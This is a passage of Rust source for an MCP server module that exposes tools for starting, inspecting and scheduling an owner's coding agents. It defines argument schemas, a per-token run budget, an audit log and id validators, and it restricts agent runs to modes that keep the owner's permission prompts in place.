//! `agents_*`, `agent_*`, `workspace*`, `project_create`, `work_*`, `files_list`,
//! `file_read`, `terminal_*`, `script*`, `schedule*`, `permissions_list`: Lucina
//! Agents, the owner's coding agents on nezopt (lucina-agentd), through
//! secretary-server `/v1/agents/*` (docs/design/agents-api.md).
//!
//! Scope `agents`, separate from `write` (docs/design/agents.md, "Security requirements"):
//!
//! - Calls carry the agents service token (`SECRETARY_MCP_AGENTS_TOKEN_FILE`), never
//!   the device token, plus `X-Lucina-Mcp-Caller: <tokenId>:<name>`. The server turns
//!   that into `X-Lucina-Origin: mcp:…`, for which agentd refuses permission answers,
//!   push, PRs, workspace archive and main checkouts. No tool here offers those.
//! - `agent_run` never forwards `verify` (a command agentd runs without asking), `env`,
//!   `toolPolicy` (preapproved tools) or `allowMainCheckout`, never picks a permission
//!   mode the provider marks dangerous (Claude `bypassPermissions`, Codex
//!   `full-access`), and refuses providers that have no permission prompts at all. So
//!   an MCP-started run can't get past the owner's permission answers.
//! - `agent_run`'s provider is optional: `"auto"` is the default (agentd picks the free agent
//!   that has quota to spare right now, else the small Claude; `kind` says what sort of work it
//!   is) and `"qwen"` is the alias of the local model `lucinacode`. A mode is checked against the provider that runs it, so with `"auto"`
//!   none is forwarded at all.
//! - `agents_providers` reads agentd's `/capabilities` (or `/providers` when the daemon
//!   has no such route): live availability, lanes, hosts and limits. `project_create`
//!   bootstraps a new repository with its own worktree (`POST /projects/init`),
//!   `work_logs` reads a work run's log, and `work_start` stays on the free lanes.
//! - Delegation depth is at most [`MAX_DEPTH`], as in lucina-delegate: a caller at that
//!   depth (a token handed to an agent run) cannot start agents or add schedules. Runs
//!   are labelled with their depth, token and caller. On top of that each token has a
//!   budget: running agents at once and runs per hour (`SECRETARY_MCP_AGENTS_*`).
//! - Schedules: a caller changes only schedules it created (label [`LABEL_TOKEN`]);
//!   anything without that label is refused (fail closed).
//! - Every call, refusals included, is appended to `$SECRETARY_MCP_DATA_DIR/agents-audit.jsonl`
//!   ([`audit`], called from `crate::mcp`), with the prompt's length and hash, not its text.
//!
//! - Terminals and scripts (phase 5): agentd shows a token only the terminals of agents
//!   it started and of the scripts it ran, and the scripts of workspaces it made or runs
//!   agents in. It can read and type into those terminals, never open or kill one, and
//!   never open a service (the proxy is the owner's). Against an agentd without these
//!   routes the tools say "not available yet".
//!
//! Schedules, full-text search and schedule counts in `agents_usage` use agentd's phase-6 routes;
//! against an older daemon schedules say "not available yet" and search falls back to names only.

use std::collections::{BTreeMap, HashMap, VecDeque};
use std::fs::OpenOptions;
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::Path;
use std::sync::Mutex;
use std::time::{Duration, Instant};

use lucina_agents::curator::{curate_activity, CurateOptions};
use lucina_agents::projection::project_rows;
use lucina_agents::TimelineRow;
use reqwest::header::{HeaderMap, HeaderValue};
use reqwest::Method;
use rmcp::model::JsonObject;
use schemars::JsonSchema;
use serde::Deserialize;
use serde_json::{json, Value};

use crate::backend::{seg, BackendError};
use crate::config::Config;
use crate::scope::{Caller, CallerKind};
use crate::store::{rfc3339, sha256_hex, unix_now};
use crate::tools::{read_message, ToolError, Tools};

/// Deepest delegation allowed: the owner's clients are 0, a run they start is 1,
/// and a caller at 1 starts nothing (lucina-delegate's `max_depth`).
pub const MAX_DEPTH: u8 = 1;
/// Longest a single tool call waits on an agent.
pub const MAX_WAIT_SECS: u64 = 50;
/// Text returned to the model from one call.
const MAX_TEXT: usize = 12_000;
const MAX_PROMPT_CHARS: usize = 50_000;
const CALL_TIMEOUT: Duration = Duration::from_secs(30);
/// One long-poll of `/wait`; progress is reported between polls.
const WAIT_SLICE_SECS: u64 = 10;
const AUDIT_FILE: &str = "agents-audit.jsonl";

/// Labels `agent_run` and `schedule_add` set (callers can't set `lucina.*` themselves).
pub const LABEL_ORIGIN: &str = "lucina.origin";
pub const LABEL_CALLER: &str = "lucina.mcp-caller";
pub const LABEL_TOKEN: &str = "lucina.mcp-token";
pub const LABEL_DEPTH: &str = "lucina.delegation-depth";
/// Labels agentd sets on the run it starts: queued (with its position), fallen back
/// from another provider, and run with browser research.
pub const LABEL_QUEUED: &str = "lucina.queued";
pub const LABEL_QUEUE_POSITION: &str = "lucina.queue-position";
pub const LABEL_FALLBACK: &str = "lucina.fallback-from";
pub const LABEL_BROWSER: &str = "lucina.browser";

/// Providers that run without any permission prompt (ZCode's headless CLI is
/// always yolo, Pi has no permission system), so an MCP run can't use them.
const UNSUPERVISED: [&str; 2] = ["zcode", "pi"];

/// What `agent_run` runs when the caller names no provider: agentd resolves it by what is
/// free right now ([`AUTO_ORDER`]).
const AUTO_PROVIDER: &str = "auto";
/// The provider `"qwen"` names: the local Qwen CLI.
const QWEN_PROVIDER: &str = "lucinacode";
/// The order agentd resolves `"auto"` in, when `/capabilities` does not say.
const AUTO_ORDER: &str = "the free agents, then claude haiku";
/// The sorts of work `kind` may name; agentd checks them too.
const KINDS: [&str; 4] = ["easy", "build", "plan", "background"];
/// The provider alias `/capabilities` does not spell out.
const DEFAULT_ALIASES: &str = "qwen -> lucinacode";
/// The lanes `work_start` may start: the free qoder lane, the daemon's own free
/// choice, and the local Qwen lane (one run at a time). A paid lane is never offered.
const WORK_LANES: [&str; 3] = ["qoder", "auto", "qwen"];
/// The project groups `project_create` may start a project in (agentd's allowlist).
const PROJECT_GROUPS: [&str; 9] = [
    "Personal",
    "Work",
    "University",
    "AI",
    "Homelab",
    "Startup",
    "Lucina",
    "Games",
    "Commissioned",
];

const PHASE5: &str = "Terminals and workspace scripts arrive with Lucina Agents phase 5; this tool is not available yet.";
const PHASE6_SCHEDULES: &str =
    "Agent schedules arrive with Lucina Agents phase 6; this tool is not available yet.";

// -- arguments ------------------------------------------------------------------

/// Arguments of `agents_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ListArgs {
    /// Only agents in this state: running, idle, error, closed, or a list bucket (attention, active, done).
    #[serde(default)]
    pub status: Option<String>,
    /// List archived agents instead of current ones.
    #[serde(default)]
    pub archived: Option<bool>,
    /// Only the agents this connection started.
    #[serde(default)]
    pub mine: Option<bool>,
    /// At most this many, newest first (default 30, max 200).
    #[serde(default)]
    pub limit: Option<u32>,
}

/// Arguments of `agent_run`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct RunArgs {
    /// The task for the coding agent, in words (up to 50000 characters).
    pub prompt: String,
    /// Provider id: "auto" (default: the free agent with quota to spare right now, else the small Claude model), "qoder" (free), "qwen" (alias for local Qwen "lucinacode"), "lucinacode", "codex", "claude", "opencode", "cursor", "copilot", "mistral", "vibe". Call agents_providers first to inspect live availability. zcode and pi are not available from the MCP.
    #[serde(default)]
    pub provider: Option<String>,
    /// What sort of work it is, for "auto": "easy" (also reading and searching), "build" (default), "plan", or "background" (nobody waits for it).
    #[serde(default)]
    pub kind: Option<String>,
    /// Model id for that provider, e.g. claude-opus-5-5 or gpt-6.1-sol (default: the provider's). qoder only runs its free model (efficient); a paid model is refused.
    #[serde(default)]
    pub model: Option<String>,
    /// Run in this workspace (a worktree from workspace_create or workspaces_list). Preferred.
    #[serde(default)]
    pub workspace_id: Option<String>,
    /// Or an absolute directory on nezopt. Main checkouts are refused: use a worktree.
    #[serde(default)]
    pub cwd: Option<String>,
    /// Short title shown in the apps (default: generated from the prompt).
    #[serde(default)]
    pub title: Option<String>,
    /// Permission mode, e.g. plan, default, acceptEdits (Claude) or read-only, auto (Codex). Modes that skip permission prompts are refused.
    #[serde(default)]
    pub mode: Option<String>,
    /// Browser research: read-only lucina-browser tools (LucinaNet on tetris) that cite each page's URL and title. Default false.
    #[serde(default)]
    pub browser: Option<bool>,
    /// How often to retry a failing provider before falling back to the next one (0-3, default 0).
    #[serde(default)]
    pub max_retries: Option<u8>,
    /// Extra labels (up to 8; keys a-z, 0-9, '.', '_', '-', not starting with lucina. or paseo.).
    #[serde(default)]
    pub labels: Option<BTreeMap<String, String>>,
    /// Seconds to wait for the first answer before returning (0-50, default 30).
    #[serde(default)]
    pub wait_seconds: Option<u64>,
    /// Host to run on: the coordinator (`tetris` after cutover, `nezopt` until then) or a worker (`surya`, `nezopt`, `tetris`).
    #[serde(default)]
    pub host: Option<String>,
}

/// Arguments of `agent_send`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct SendArgs {
    /// The agent's id (or a unique prefix of it, as agents_list shows).
    pub agent_id: String,
    /// The follow-up message.
    pub prompt: String,
    /// true: add it to the running turn (steer). false (default): interrupt the running turn and start a new one.
    #[serde(default)]
    pub steer: Option<bool>,
    /// Seconds to wait for its answer (0-50, default 0).
    #[serde(default)]
    pub wait_seconds: Option<u64>,
}

/// Arguments of `agent_inspect`, `agent_stop`, `agent_archive`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct AgentArgs {
    /// The agent's id (or a unique prefix of it).
    pub agent_id: String,
}

/// Arguments of `agents_left` (`GET /left`).
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct LeftArgs {
    /// Filter by lead code (e.g. TC).
    #[serde(default)]
    pub lead: Option<String>,
    /// Filter by repository name (e.g. SecretaryIOS).
    #[serde(default)]
    pub repo: Option<String>,
    /// Filter by session id.
    #[serde(default)]
    pub session: Option<String>,
    /// Include clean merged rows.
    #[serde(default)]
    pub all: Option<bool>,
}

/// Arguments of `agent_resume` (`POST /agents/resume`).
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ResumeArgs {
    /// Agent ids, run ids, or workspaces to resume.
    #[serde(default)]
    pub targets: Vec<String>,
    /// Filter by lead code (e.g. TC).
    #[serde(default)]
    pub lead: Option<String>,
    /// Resume all cut-off agents.
    #[serde(default)]
    pub all_cut_off: Option<bool>,
    /// Override provider.
    #[serde(default)]
    pub provider: Option<String>,
    /// Override model.
    #[serde(default)]
    pub model: Option<String>,
    /// Preview only without starting or queueing runs.
    #[serde(default)]
    pub dry_run: Option<bool>,
    /// Resume again even if already completed/resumed.
    #[serde(default)]
    pub again: Option<bool>,
}

/// Arguments of `agents_archive` (`POST /agents/archive`).
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ArchiveManyArgs {
    /// Agent ids, run ids, or workspaces to archive.
    #[serde(default)]
    pub targets: Vec<String>,
    /// Filter by lead code (e.g. TC).
    #[serde(default)]
    pub lead: Option<String>,
    /// Filter by repository name (e.g. SecretaryIOS).
    #[serde(default)]
    pub repo: Option<String>,
    /// Only ended agents (done, error, or stopped).
    #[serde(default)]
    pub ended: Option<bool>,
    /// Only agents older than this duration (e.g. 2d, 12h, 30m).
    #[serde(default)]
    pub older_than: Option<String>,
    /// Preview only; change nothing.
    #[serde(default)]
    pub dry_run: Option<bool>,
    /// Override safety checks only for agents explicitly named by id.
    #[serde(default)]
    pub force: Option<bool>,
}

/// Arguments of `agents_unarchive` (`POST /agents/unarchive`).
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct UnarchiveManyArgs {
    /// Agent ids, run ids, or workspaces to unarchive.
    #[serde(default)]
    pub targets: Vec<String>,
    /// Filter by lead code (e.g. TC).
    #[serde(default)]
    pub lead: Option<String>,
    /// Filter by repository name (e.g. SecretaryIOS).
    #[serde(default)]
    pub repo: Option<String>,
    /// Only ended agents (done, error, or stopped).
    #[serde(default)]
    pub ended: Option<bool>,
    /// Only agents older than this duration (e.g. 2d, 12h, 30m).
    #[serde(default)]
    pub older_than: Option<String>,
    /// Preview only; change nothing.
    #[serde(default)]
    pub dry_run: Option<bool>,
}

/// Arguments of `agent_logs`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct LogsArgs {
    /// The agent's id (or a unique prefix of it).
    pub agent_id: String,
    /// Only the last N entries (messages, tool calls); default 40, 0 = all (the text is still cut at about 12000 characters, keeping the end).
    #[serde(default)]
    pub tail: Option<u32>,
}

/// Arguments of `work_logs`: the log of a delegated work job.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkLogsArgs {
    /// The work job's id, as work_list and work_start show it.
    pub job_id: String,
    /// Only the last N lines; default 200, max 1000.
    #[serde(default)]
    pub tail: Option<u32>,
}

/// Arguments of `agent_wait`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WaitArgs {
    /// The agent's id (or a unique prefix of it).
    pub agent_id: String,
    /// Seconds to wait (1-50, default 45).
    #[serde(default)]
    pub wait_seconds: Option<u64>,
}

/// Arguments of `agents_search`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct SearchArgs {
    /// Words to find in titles, ids, directories, providers, models and labels.
    pub q: String,
    /// Also search archived agents (default true).
    #[serde(default)]
    pub archived: Option<bool>,
    /// At most this many (default 20).
    #[serde(default)]
    pub limit: Option<u32>,
}

/// Arguments of `workspaces_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkspacesArgs {
    /// Only workspaces whose project, title, branch or directory contains this.
    #[serde(default)]
    pub q: Option<String>,
    /// Also list workspaces whose directory is gone from nezopt (default false: hidden).
    #[serde(default)]
    pub include_missing: Option<bool>,
}

/// Arguments of `workspace_create`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkspaceCreateArgs {
    /// The repository's main checkout on nezopt, absolute, e.g. /home/nez/Projects/Lucina/SecretaryIOS.
    pub repo_path: String,
    /// Branch and worktree name (a-z, 0-9, '-'); default: generated from the title or prompt.
    #[serde(default)]
    pub branch: Option<String>,
    /// Branch or ref to start from (default: the repository's base branch).
    #[serde(default)]
    pub base: Option<String>,
    /// Title shown in the apps.
    #[serde(default)]
    pub title: Option<String>,
    /// The task you will give the first agent: the title and branch are named after it.
    #[serde(default)]
    pub prompt: Option<String>,
}

/// Arguments of `project_create`: a brand-new repository, and its own worktree.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ProjectCreateArgs {
    /// The project's name, in words, e.g. "Quant Literature" (1-80 characters).
    pub name: String,
    /// The owner's project group (default Personal): Personal, Work, University, AI, Homelab, Startup, Lucina, Games, Commissioned.
    #[serde(default)]
    pub group: Option<String>,
    /// What the project is for, shown to the owner (up to 4000 characters).
    #[serde(default)]
    pub description: Option<String>,
    /// Create the first isolated worktree as well (default true).
    #[serde(default)]
    pub create_workspace: Option<bool>,
    /// The first worktree's branch and name (default work-initial).
    #[serde(default)]
    pub workspace_branch: Option<String>,
    /// When a project of that name exists: "error" (default) or "reuse".
    #[serde(default)]
    pub if_exists: Option<String>,
}

/// Arguments of `workspace_diff`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct DiffArgs {
    pub workspace_id: String,
    /// uncommitted (working tree), base (commits since the base branch) or all (default).
    #[serde(default)]
    pub mode: Option<DiffMode>,
    /// Only this file (path relative to the workspace).
    #[serde(default)]
    pub path: Option<String>,
}

#[derive(Debug, Clone, Copy, Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum DiffMode {
    Uncommitted,
    Base,
    All,
}

impl DiffMode {
    fn as_str(self) -> &'static str {
        match self {
            DiffMode::Uncommitted => "uncommitted",
            DiffMode::Base => "base",
            DiffMode::All => "all",
        }
    }
}

/// Arguments of `files_list`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct FilesArgs {
    pub workspace_id: String,
    /// Directory relative to the workspace (default: its root).
    #[serde(default)]
    pub path: Option<String>,
}

/// Arguments of `file_read`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct FileReadArgs {
    pub workspace_id: String,
    /// File path relative to the workspace.
    pub path: String,
    /// Start at this character, for files longer than one page (about 12000 characters).
    #[serde(default)]
    pub offset: Option<usize>,
}

/// Arguments of `permissions_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PermissionsArgs {
    /// Also show answered and expired requests.
    #[serde(default)]
    pub all: Option<bool>,
}

/// Arguments of `terminal_list` and `scripts_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkspaceArgs {
    #[serde(default)]
    pub workspace_id: Option<String>,
}

/// Arguments of `terminal_read`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct TerminalArgs {
    pub terminal_id: String,
    /// How many of the last lines to show (default 200, at most 2000).
    #[serde(default)]
    pub lines: Option<u32>,
}

/// Arguments of `terminal_send`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct TerminalSendArgs {
    /// A terminal an agent owns.
    pub terminal_id: String,
    /// Text to type (e.g. "y\n"), or one key token: Enter, Tab, Escape, Space, BSpace,
    /// Up, Down, Left, Right, Home, End, PageUp, PageDown, F1-F12, with C-/M-/S-
    /// prefixes (C-c, S-Tab).
    pub keys: String,
    /// Type `keys` exactly as given, even when it looks like a key token.
    #[serde(default)]
    pub literal: Option<bool>,
}

/// Arguments of `script_start` and `script_stop`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ScriptArgs {
    pub workspace_id: String,
    /// A script name from the workspace's paseo.json (scripts_list).
    pub script: String,
}

/// Arguments of `schedule_add`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ScheduleAddArgs {
    /// Cron expression in the owner's time zone, e.g. "0 7 * * 1-5".
    pub cron: String,
    /// Provider id, as for agent_run.
    pub provider: String,
    /// What the agent does each time.
    pub prompt: String,
    #[serde(default)]
    pub workspace_id: Option<String>,
    #[serde(default)]
    pub cwd: Option<String>,
    #[serde(default)]
    pub title: Option<String>,
}

/// Arguments of `schedule_remove`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ScheduleArgs {
    pub schedule_id: String,
}

/// No arguments.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct NoArgs {}

/// Arguments of `catalog_get`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct CatalogGetArgs {
    /// A component id from the catalog, e.g. pokoin-db-writer, lucina-rs, pi-home (catalog_health lists the unhealthy ones).
    pub id: String,
}

/// Arguments of `catalog_impact`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct CatalogImpactArgs {
    /// Component ids to treat as down together (1-20), e.g. ["pi-home"] or ["pokoin-db-writer"].
    pub ids: Vec<String>,
}

/// Arguments of `catalog_health`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct CatalogHealthArgs {
    /// One component; without it, everything that is not healthy right now.
    #[serde(default)]
    pub id: Option<String>,
    /// Rescan that component's host now instead of reading the last 5-minute scan (needs id; slower).
    #[serde(default)]
    pub live: Option<bool>,
}

/// What `id_new` mints. Leads, areas and versions are the owner's ledger headings and are
/// not in this enum, so a caller cannot even ask for one.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum IdKind {
    Run,
    Change,
    Finding,
}

impl IdKind {
    fn as_str(self) -> &'static str {
        match self {
            IdKind::Run => "run",
            IdKind::Change => "change",
            IdKind::Finding => "finding",
        }
    }
}

/// How much a work run may spend on the host.
#[derive(Debug, Clone, Copy, Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum WorkCost {
    Light,
    Build,
}

impl WorkCost {
    fn as_str(self) -> &'static str {
        match self {
            WorkCost::Light => "light",
            WorkCost::Build => "build",
        }
    }
}

/// Arguments of `id_new`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct IdNewArgs {
    /// What to mint: run, change or finding. Leads, areas and versions belong to the owner.
    pub kind: IdKind,
    /// The lead it belongs to (LA), e.g. TM. Required for a run and a change.
    #[serde(default)]
    pub lead: Option<String>,
    /// For a finding: the area (AR) it was found in.
    #[serde(default)]
    pub area: Option<String>,
    /// One line on what it is (up to 200 characters).
    pub title: String,
    /// Related ids, paths or links (up to 20, 300 characters each).
    #[serde(default)]
    pub refs: Option<Vec<String>>,
}

/// Arguments of `id_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct IdListArgs {
    /// Only rows of this lead (LA).
    #[serde(default)]
    pub lead: Option<String>,
    /// Only this kind: run, change, version, finding, lead or area.
    #[serde(default)]
    pub kind: Option<String>,
    /// Only rows in this state (open, done, …).
    #[serde(default)]
    pub state: Option<String>,
    /// Words to find in the rows.
    #[serde(default)]
    pub q: Option<String>,
}

/// Arguments of `id_trace`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct IdArgs {
    /// The id itself, e.g. TM-C035 (from id_new, id_list or the owner's ledger).
    pub id: String,
}

/// Arguments of `pipeline_task_start`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PipelineTaskStartArgs {
    /// What the task is, in one line (up to 200 characters).
    pub title: String,
    /// The repository to work in: its name or an absolute path on nezopt (default: SecretaryIOS).
    #[serde(default)]
    pub repo: Option<String>,
    /// Branch and worktree name (a-z, 0-9, '-'); default: generated from the title.
    #[serde(default)]
    pub branch: Option<String>,
}

/// Arguments of `work_start`: a run on the free qoder lane. There is no `verify` field and
/// none is accepted (`deny_unknown_fields`) — the commands a run is checked with stay the owner's.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkStartArgs {
    /// The lead the run works for (LA), e.g. TM.
    pub lead: String,
    /// The change it works for (e.g. TM-C035); it must be in the ledger, id_new makes one.
    pub change: String,
    /// What to do, in words (up to 50000 characters).
    pub spec: String,
    /// The worktree to work in, absolute. One of `workspace` or `workspace_id`.
    #[serde(default)]
    pub workspace: Option<String>,
    /// Or the id of a worktree from workspaces_list / workspace_create.
    #[serde(default)]
    pub workspace_id: Option<String>,
    /// Host to run on: nezopt (default), surya or s20.
    #[serde(default)]
    pub host: Option<String>,
    /// The scheduler lane: "qoder" (default, the free one), "auto" (the daemon's own choice, free providers only) or "qwen" (the local Qwen lane, one run at a time). A paid lane is refused.
    #[serde(default)]
    pub lane: Option<String>,
    /// build (it compiles or tests, default) or light (reading, reports, small edits).
    #[serde(default)]
    pub cost: Option<WorkCost>,
    /// A path relative to the workspace the run must leave behind.
    #[serde(default)]
    pub expect: Option<String>,
    /// Short title shown in the apps (default: from the change).
    #[serde(default)]
    pub title: Option<String>,
}

/// Arguments of `work_list`.
#[derive(Debug, Default, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkListArgs {
    /// Only runs of this lead (LA).
    #[serde(default)]
    pub lead: Option<String>,
    /// Also runs the owner started directly (default true).
    #[serde(default)]
    pub direct: Option<bool>,
    /// Also runs that finished a while ago.
    #[serde(default)]
    pub old: Option<bool>,
}

/// Arguments of `work_show`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkArgs {
    /// The run's id (la-r…) from work_start or work_list.
    pub job_id: String,
}

/// Arguments of `work_wait`.
#[derive(Debug, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct WorkWaitArgs {
    /// The run's id (la-r…) from work_start or work_list.
    pub job_id: String,
    /// Seconds to wait (1-50, default 45); call again while it still runs.
    #[serde(default)]
    pub wait_seconds: Option<u64>,
}

// -- run budget ----------------------------------------------------------------

/// `agent_run` times per token over the last hour.
#[derive(Default)]
pub struct RunLog(Mutex<HashMap<String, VecDeque<Instant>>>);

impl RunLog {
    /// Takes one run from `token`'s hourly budget; false when it is spent.
    pub fn reserve(&self, token: &str, per_hour: usize) -> bool {
        let mut m = self.0.lock().unwrap_or_else(|p| p.into_inner());
        let q = m.entry(token.to_owned()).or_default();
        while q
            .front()
            .is_some_and(|t| t.elapsed() >= Duration::from_secs(3600))
        {
            q.pop_front();
        }
        if q.len() >= per_hour {
            return false;
        }
        q.push_back(Instant::now());
        true
    }

    /// Gives back the run [`Self::reserve`] took when it never started.
    pub fn release(&self, token: &str) {
        let mut m = self.0.lock().unwrap_or_else(|p| p.into_inner());
        if let Some(q) = m.get_mut(token) {
            q.pop_back();
        }
    }
}

// -- outcome and audit ------------------------------------------------------------

/// What one tool call answers, and the agent or workspace it acted on (for the audit).
pub struct Outcome {
    pub text: String,
    pub target: Option<String>,
}

impl Outcome {
    fn text(text: String) -> Self {
        Self { text, target: None }
    }
}

/// Appends one line to `agents-audit.jsonl` (0600) and logs it on
/// `secretary_mcp::audit`. Best effort: a failed write never fails the call.
pub fn audit(
    dir: &Path,
    tool: &str,
    c: &Caller,
    args: &JsonObject,
    result: Result<Option<&str>, &str>,
) {
    let prompt = args.get("prompt").and_then(Value::as_str);
    let target = match result {
        Ok(Some(t)) => Some(t.to_owned()),
        _ => ["agent_id", "workspace_id", "schedule_id", "terminal_id"]
            .iter()
            .find_map(|k| args.get(*k).and_then(Value::as_str))
            .map(|s| s.chars().take(80).collect()),
    };
    let line = json!({
        "ts": rfc3339(unix_now()),
        "tool": tool,
        "caller": c.name,
        "auth": if c.kind == CallerKind::OAuth { "oauth" } else { "token" },
        "tokenId": c.id,
        "depth": c.depth,
        "ok": result.is_ok(),
        "target": target,
        "promptChars": prompt.map(|p| p.chars().count()),
        "promptSha256": prompt.map(|p| sha256_hex(p)[..16].to_owned()),
        "error": result.err().map(|e| e.chars().take(300).collect::<String>()),
    });
    tracing::info!(target: "secretary_mcp::audit", event = "agents_call", tool, caller = %c.name, id = %c.id, ok = result.is_ok());
    let write = || -> std::io::Result<()> {
        crate::store::ensure_dir(dir)?;
        let mut f = OpenOptions::new()
            .create(true)
            .append(true)
            .mode(0o600)
            .open(dir.join(AUDIT_FILE))?;
        let mut s = line.to_string();
        s.push('\n');
        f.write_all(s.as_bytes())
    };
    if let Err(e) = write() {
        tracing::warn!(target: "secretary_mcp::audit", error = %e, "agents audit line not written");
    }
}

// -- validation -----------------------------------------------------------------

fn bad(msg: impl Into<String>) -> ToolError {
    ToolError(read_message(msg.into()))
}

fn parse<T: serde::de::DeserializeOwned>(args: &JsonObject) -> Result<T, ToolError> {
    serde_json::from_value(Value::Object(args.clone()))
        .map_err(|e| bad(format!("Invalid arguments: {e}")))
}

fn word(s: &str, max: usize, extra: &[u8]) -> bool {
    (1..=max).contains(&s.len())
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || extra.contains(&b))
}

fn agent_ref(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if word(s, 64, b"-") {
        Ok(s)
    } else {
        Err(bad(
            "`agent_id` is an agent id (or a unique prefix) from agents_list",
        ))
    }
}

fn terminal_ref(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if word(s, 64, b"-_") {
        Ok(s)
    } else {
        Err(bad(
            "`terminal_id` is a terminal id (term_…) from terminal_list",
        ))
    }
}

fn script_ref(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if word(s, 64, b"-_.:") {
        Ok(s)
    } else {
        Err(bad("`script` is a script name from scripts_list"))
    }
}

/// An older agentd without the phase 5 routes.
fn no_terminals(e: BackendError, found: &[&str]) -> ToolError {
    if (e.status == 404 || e.status == 405) && !found.contains(&e.code.as_str()) {
        bad(PHASE5)
    } else {
        refusal(e)
    }
}

fn terminal_line(t: &Value) -> String {
    let mut out = format!(
        "- {} · {} · {}",
        str_of(t, "id"),
        str_of(t, "name"),
        str_of(t, "status")
    );
    if let Some(code) = t["exitCode"].as_i64() {
        out.push_str(&format!(" (exit {code})"));
    }
    out.push_str(&format!(" · {}", str_of(t, "cwd")));
    if let Some(s) = t["scriptName"].as_str() {
        out.push_str(&format!(" · script {s}"));
    } else if let Some(a) = t["agentId"].as_str() {
        out.push_str(&format!(
            " · agent {}",
            a.chars().take(8).collect::<String>()
        ));
    }
    if let Some(a) = t["activity"].as_str() {
        out.push_str(&format!(" · {a}"));
    }
    let ports: Vec<String> = t["ports"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|p| p["port"].as_u64())
        .map(|p| p.to_string())
        .collect();
    if !ports.is_empty() {
        out.push_str(&format!(" · listening on {}", ports.join(", ")));
    }
    out
}

fn script_line(x: &Value) -> String {
    let mut out = format!(
        "- {} · {} · {}",
        str_of(x, "scriptName"),
        str_of(x, "type"),
        str_of(x, "lifecycle")
    );
    if let Some(p) = x["port"].as_u64() {
        out.push_str(&format!(" · port {p}"));
    }
    if let Some(h) = x["health"].as_str() {
        out.push_str(&format!(" · {h}"));
    }
    if let Some(c) = x["exitCode"].as_i64() {
        out.push_str(&format!(" · exit {c}"));
    }
    if let Some(t) = x["terminalId"].as_str() {
        out.push_str(&format!(" · terminal {t}"));
    }
    if let Some(c) = x["command"].as_str() {
        out.push_str(&format!(" · `{}`", c.chars().take(120).collect::<String>()));
    }
    out
}

fn workspace_ref(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if word(s, 64, b"-_") {
        Ok(s)
    } else {
        Err(bad(
            "`workspace_id` is a workspace id (wks_…) from workspaces_list or workspace_create",
        ))
    }
}

fn text(field: &str, s: &str, max: usize) -> Result<String, ToolError> {
    let t = s.trim();
    if t.is_empty() || t.chars().count() > max {
        return Err(bad(format!("`{field}` must be 1-{max} characters")));
    }
